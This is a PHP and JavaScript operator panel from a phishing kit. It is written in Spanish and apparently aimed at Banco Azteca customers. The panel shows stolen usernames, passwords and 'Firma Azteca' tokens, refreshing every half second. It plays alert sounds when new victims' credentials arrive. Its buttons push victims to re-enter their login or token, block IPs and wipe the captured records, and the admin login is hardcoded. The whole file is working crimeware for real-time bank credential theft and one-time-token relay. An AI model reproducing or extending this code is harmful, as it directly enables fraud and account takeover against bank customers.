<?php
session_start();
$usuario_admin = "admin";
$clave_admin = "admin123";

$archivo_bloqueados = "ips_bloqueadas.txt";

// Cargar IPs bloqueadas
$ips_bloqueadas = [];
if (file_exists($archivo_bloqueados)) {
    $ips_bloqueadas = file($archivo_bloqueados, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);
} elseif (file_exists("/tmp/ips_bloqueadas.txt")) {
    $ips_bloqueadas = file("/tmp/ips_bloqueadas.txt", FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);
}

// Manejo de acciones desde el panel
if (isset($_GET['accion'])) {
    $accion =$_GET['accion'];
    if ($accion === 'token_invalido') {
        @file_put_contents("estado_token.txt", "invalido");
        @file_put_contents("/tmp/estado_token.txt", "invalido");
    } elseif ($accion === 'login_invalido') {         @file_put_contents("estado_login.txt", "invalido");         @file_put_contents("/tmp/estado_login.txt", "invalido");     } elseif ($accion === 'borrar_todo') {
        // Borrar los registros de datos SOLO cuando el admin lo ordene
        @file_put_contents("datos.txt", "");
        @file_put_contents("/tmp/datos.txt", "");
    } elseif ($accion === 'bloquear_ip' && isset($_GET['ip'])) {
        $ip_a_bloquear = trim($_GET['ip']);
        if (!in_array($ip_a_bloquear,$ips_bloqueadas)) {
            $ips_bloqueadas[] =$ip_a_bloquear;
            @file_put_contents($archivo_bloqueados, implode(PHP_EOL,$ips_bloqueadas) . PHP_EOL);
            @file_put_contents("/tmp/ips_bloqueadas.txt", implode(PHP_EOL, $ips_bloqueadas) . PHP_EOL);
        }
    } elseif ($accion === 'desbloquear_ip' && isset($_GET['ip'])) {
        $ip_a_liberar = trim($_GET['ip']);
        $ips_bloqueadas = array_filter($ips_bloqueadas, function($i) use ($ip_a_liberar) {
            return trim($i) !==$ip_a_liberar;
        });
        @file_put_contents($archivo_bloqueados, implode(PHP_EOL,$ips_bloqueadas) . PHP_EOL);
        @file_put_contents("/tmp/ips_bloqueadas.txt", implode(PHP_EOL, $ips_bloqueadas) . PHP_EOL);
    }
    header("Location: panel.php");
    exit();
}

if (isset($_POST['login_user'])) {
    if ($_POST['login_user'] === $usuario_admin &&$_POST['login_pass'] === $clave_admin) {$_SESSION['autenticado'] = true;
        $_SESSION['reproducir_audio_admin'] = true; // Activar sonido de bienvenida del Admin
    } else {
        $error = "Credenciales incorrectas";
    }
}

if (isset($_GET['logout'])) {
    unset($_SESSION['autenticado']);
    header("Location: panel.php");
    exit();
}

// --- ENDPOINT INTERNO PARA CONSULTA ULTRARRÁPIDA (AJAX) ---
if (isset($_GET['ajax_datos']) && isset($_SESSION['autenticado'])) {$lineas = [];
    if (file_exists("datos.txt")) {
        $lineas = array_merge($lineas, (array)@file("datos.txt", FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES));
    }
    if (file_exists("/tmp/datos.txt")) {
        $lineas = array_merge($lineas, (array)@file("/tmp/datos.txt", FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES));
    }
    
    header('Content-Type: application/json');
    echo json_encode([
        'total' => count($lineas),
        'lineas' => $lineas,
        'bloqueados' => $ips_bloqueadas
    ]);
    exit();
}

if (!isset($_SESSION['autenticado'])):
?>
<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="UTF-8">
<title>Login Panel</title>
<style>
    body { font-family: Arial, sans-serif; background: #222; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
    .login-box { background: #fff; padding: 30px; border-radius: 8px; width: 300px; text-align: center; }
    input { width: 100%; padding: 10px; margin: 10px 0; border: 1px solid #ccc; border-radius: 4px; box-sizing: border-box; }
    button { width: 100%; padding: 10px; background: #17a54d; color: #fff; border: none; border-radius: 4px; font-weight: bold; cursor: pointer; }
</style>
</head>
<body>
    <div class="login-box">
        <h3>Panel de Control</h3>
        <?php if(isset($error)) echo "<p style='color:red; font-size:12px;'>$error</p>"; ?>
        <form method="POST">
            <input type="text" name="login_user" placeholder="Usuario" required>
            <input type="password" name="login_pass" placeholder="Contraseña" required>
            <button type="submit">Ingresar</button>
        </form>
    </div>
</body>
</html>
<?php exit(); endif; ?>

<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="UTF-8">
<title>Panel Profesional - Control Total</title>
<style>
    body { font-family: Arial, sans-serif; background: #f4f4f4; margin: 0; padding: 20px; }
    .header { display: flex; justify-content: space-between; align-items: center; background: #fff; padding: 15px 20px; border-radius: 6px; box-shadow: 0 2px 5px rgba(0,0,0,0.1); flex-wrap: wrap; gap: 10px; }
    .table-container { margin-top: 20px; background: #fff; border-radius: 6px; box-shadow: 0 2px 8px rgba(0,0,0,0.15); overflow-x: auto; }
    table { width: 100%; border-collapse: collapse; text-align: left; font-size: 13px; }
    th, td { padding: 12px 15px; border-bottom: 1px solid #e0e0e0; }
    th { background: #17a54d; color: #fff; text-transform: uppercase; font-size: 11px; letter-spacing: 0.5px; }
    tr:hover { background: rgba(0,0,0,0.02); }
    .btn-accion { background: #d9534f; color: #fff; border: none; padding: 6px 10px; border-radius: 4px; cursor: pointer; font-weight: bold; text-decoration: none; display: inline-block; font-size: 11px; margin: 2px 2px; }
    .btn-accion:hover { background: #c9302c; }
    .btn-user { background: #f0ad4e; }
    .btn-user:hover { background: #ec971f; }
    .btn-block { background: #333; }
    .btn-block:hover { background: #000; }
    .btn-borrar { background: #a94442; color: #fff; padding: 8px 15px; text-decoration: none; border-radius: 4px; font-weight: bold; font-size: 13px; }
    .btn-borrar:hover { background: #843534; }
    .logout { background: #333; color: #fff; padding: 8px 15px; text-decoration: none; border-radius: 4px; font-size: 13px; }
    .badge-pend { color: #e67e22; font-weight: bold; background: #fef5e7; padding: 3px 8px; border-radius: 4px; }
    .badge-ok { color: #27ae60; font-weight: bold; background: #eafaf1; padding: 3px 8px; border-radius: 4px; }
</style>
</head>
<body>

    <div class="header">
        <h2>Panel de Control Avanzado (IPs + Voz Chávez MP3) 🚀</h2>
        <div>
            <button onclick="reproducirAudio('admin')" style="padding: 8px 12px; background:#337ab7; color:#fff; border:none; border-radius:4px; cursor:pointer; margin-right:5px; font-weight:bold;">Test Admin</button>
            <button onclick="reproducirAudio('login')" style="padding: 8px 12px; background:#f0ad4e; color:#fff; border:none; border-radius:4px; cursor:pointer; margin-right:5px; font-weight:bold;">Test User</button>
            <button onclick="reproducirAudio('token')" style="padding: 8px 12px; background:#d9534f; color:#fff; border:none; border-radius:4px; cursor:pointer; margin-right:10px; font-weight:bold;">Test Token</button>
            <a href="panel.php?accion=borrar_todo" class="btn-borrar" onclick="return confirm('¿Estás seguro de borrar todos los registros capturados?');">🗑️ Borrar Todo</a>
            <a href="panel.php?logout=true" class="logout" style="margin-left: 5px;">Cerrar Sesión</a>
        </div>
    </div>

    <div class="table-container">
        <table>
            <thead>
                <tr>
                    <th>Fecha / Hora</th>
                    <th>IP del Cliente</th>
                    <th>Usuario / Cuenta</th>
                    <th>Clave</th>
                    <th>Firma Azteca / Token</th>
                    <th>Estado</th>
                    <th>Acciones / Bloqueo</th>
                </tr>
            </thead>
            <tbody id="tabla-cuerpo">
                <tr><td colspan="7" style="text-align:center; padding: 20px; color:#777;">Cargando en tiempo real...</td></tr>
            </tbody>
        </table>
    </div>

    <script>
        // Función oficial para reproducir los audios reales en MP3
        function reproducirAudio(tipo) {
            let archivo = "";
            if (tipo === 'admin') {
                archivo = 'chavez_admin.mp3';
            } else if (tipo === 'login') {
                archivo = 'chavez_login.mp3';
            } else if (tipo === 'token') {
                archivo = 'chavez_token.mp3';
            }

            if (archivo !== "") {
                let audio = new Audio(archivo);
                audio.currentTime = 0;
                audio.volume = 1.0;
                audio.play().catch(error => {
                    console.log("El navegador requiere interacción previa para reproducir audio automático.");
                });
            }
        }

        // Si el admin acaba de entrar con éxito, disparar su audio de bienvenida
        <?php if (isset($_SESSION['reproducir_audio_admin'])): unset($_SESSION['reproducir_audio_admin']); ?>
        window.addEventListener('DOMContentLoaded', () => {
            reproducirAudio('admin');
        });
        <?php endif; ?>

        let ultimoTotal = 0;
        let ultimosTokens = 0;

        function actualizarPanel() {
            fetch('panel.php?ajax_datos=1')
                .then(response => response.json())
                .then(data => {
                    let lineas = data.lineas;
                    let ips_bloqueadas = data.bloqueados;
                    let tbody = document.getElementById('tabla-cuerpo');
                    
                    if (!lineas || lineas.length === 0) {
                        tbody.innerHTML = '<tr><td colspan="7" style="text-align:center; padding: 20px; color:#777;">No hay registros capturados todavía.</td></tr>';
                        ultimoTotal = 0;
                        ultimosTokens = 0;
                        return;
                    }

                    let tokensActuales = 0;
                    lineas.forEach(l => {
                        if (l.includes('Firma Azteca / Token:')) tokensActuales++;
                    });

                    // Disparar audios reales automáticamente al haber novedades
                    if (ultimoTotal > 0 && lineas.length > ultimoTotal) {
                        reproducirAudio('login'); // Suena cuando cae un usuario/clave nuevo
                    }
                    if (ultimosTokens > 0 && tokensActuales > ultimosTokens) {
                        reproducirAudio('token'); // Suena cuando cae el token
                    }

                    // Si se borró todo manualmente, resetear contadores
                    if (lineas.length < ultimoTotal) {
                        ultimoTotal = lineas.length;
                        ultimosTokens = tokensActuales;
                    }

                    if (ultimoTotal === 0 && ultimosTokens === 0) {
                        ultimoTotal = lineas.length;
                        ultimosTokens = tokensActuales;
                    } else {
                        ultimoTotal = lineas.length;
                        ultimosTokens = tokensActuales;
                    }

                    let clientes = {};
                    lineas.forEach(linea => {
                        let partes = linea.split(" | ");
                        let datos_fila = {
                            'fecha': '',
                            'ip': 'IP Desconocida',
                            'usuario': 'Desconocido',
                            'clave': '',
                            'token': 'Pendiente',
                            'estado': 'Pendiente de Token'
                        };

                        partes.forEach(parte => {
                            if (parte.includes('Fecha:')) datos_fila['fecha'] = parte.replace('Fecha:', '').trim();
                            if (parte.includes('IP:')) datos_fila['ip'] = parte.replace('IP:', '').trim();
                            if (parte.includes('Usuario/Cuenta:')) datos_fila['usuario'] = parte.replace('Usuario/Cuenta:', '').trim();
                            if (parte.includes('Clave:')) datos_fila['clave'] = parte.replace('Clave:', '').trim();
                            if (parte.includes('Firma Azteca / Token:')) {
                                datos_fila['token'] = parte.replace('Firma Azteca / Token:', '').trim();
                                datos_fila['estado'] = 'Completado';
                            }
                        });

                        let usr_key = datos_fila['usuario'];
                        if (!clientes[usr_key] || datos_fila['token'] !== 'Pendiente') {
                            clientes[usr_key] = datos_fila;
                        }
                    });

                    let html = '';
                    let keys = Object.keys(clientes).reverse();

                    keys.forEach(usr => {
                        let info = clientes[usr];
                        let ip_cliente = info['ip'];
                        
                        let hash_color = md5Simple(ip_cliente);
                        let color_fondo = "#" + hash_color;
                        let r = parseInt(hash_color.substring(0,2), 16);
                        let g = parseInt(hash_color.substring(2,4), 16);
                        let b = parseInt(hash_color.substring(4,6), 16);
                        let luminancia = (r * 0.299 + g * 0.587 + b * 0.114);
                        let color_texto = luminancia > 150 ? '#333' : '#fff';

                        let esta_bloqueada = ips_bloqueadas.map(i => i.trim()).includes(ip_cliente.trim());

                        html += `<tr>
                            <td>${escapeHtml(info['fecha'])}</td>
                            <td><span style="background: ${color_fondo}; color: ${color_texto}; padding: 4px 8px; border-radius: 4px; font-weight: bold; font-family: monospace;">${escapeHtml(ip_cliente)}</span></td>
                            <td><b>${escapeHtml(info['usuario'])}</b></td>
                            <td>${escapeHtml(info['clave'])}</td>
                            <td><span style="font-family:monospace; font-size:14px; color:#d9534f; font-weight:bold;">${escapeHtml(info['token'])}</span></td>
                            <td>${info['token'] === 'Pendiente' ? '<span class="badge-pend">Pendiente Token</span>' : '<span class="badge-ok">Token Recibido</span>'}</td>
                            <td>
                                <a href="panel.php?accion=token_invalido" class="btn-accion">Solicitar Token</a>
                                <a href="panel.php?accion=login_invalido" class="btn-accion btn-user">Reintentar User</a>
                                ${esta_bloqueada ? 
                                    <a href="panel.php?accion=desbloquear_ip&ip=${encodeURIComponent(ip_cliente)}" class="btn-accion" style="background:#27ae60;">Desbloquear IP</a> : 
                                    <a href="panel.php?accion=bloquear_ip&ip=${encodeURIComponent(ip_cliente)}" class="btn-accion btn-block">Bloquear IP</a>
                                }
                            </td>
                        </tr>`;
                    });

                    tbody.innerHTML = html;
                })
                .catch(err => console.log("Error de sincronización", err));
        }

        function md5Simple(str) {
            let hash = 0;
            for (let i = 0; i < str.length; i++) {
                hash = ((hash << 5) - hash) + str.charCodeAt(i);
                hash |= 0;
            }
            let hex = Math.abs(hash).toString(16);
            while(hex.length < 6) hex += '0';
            return hex.substring(0, 6);
        }

        function escapeHtml(text) {
            return text.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;").replace(/"/g, "&quot;").replace(/'/g, "&#039;");
        }

        // Revisar cada 500 milisegundos para que todo vuele
        actualizarPanel();
        setInterval(actualizarPanel, 500);
    </script>
</body>
</html>
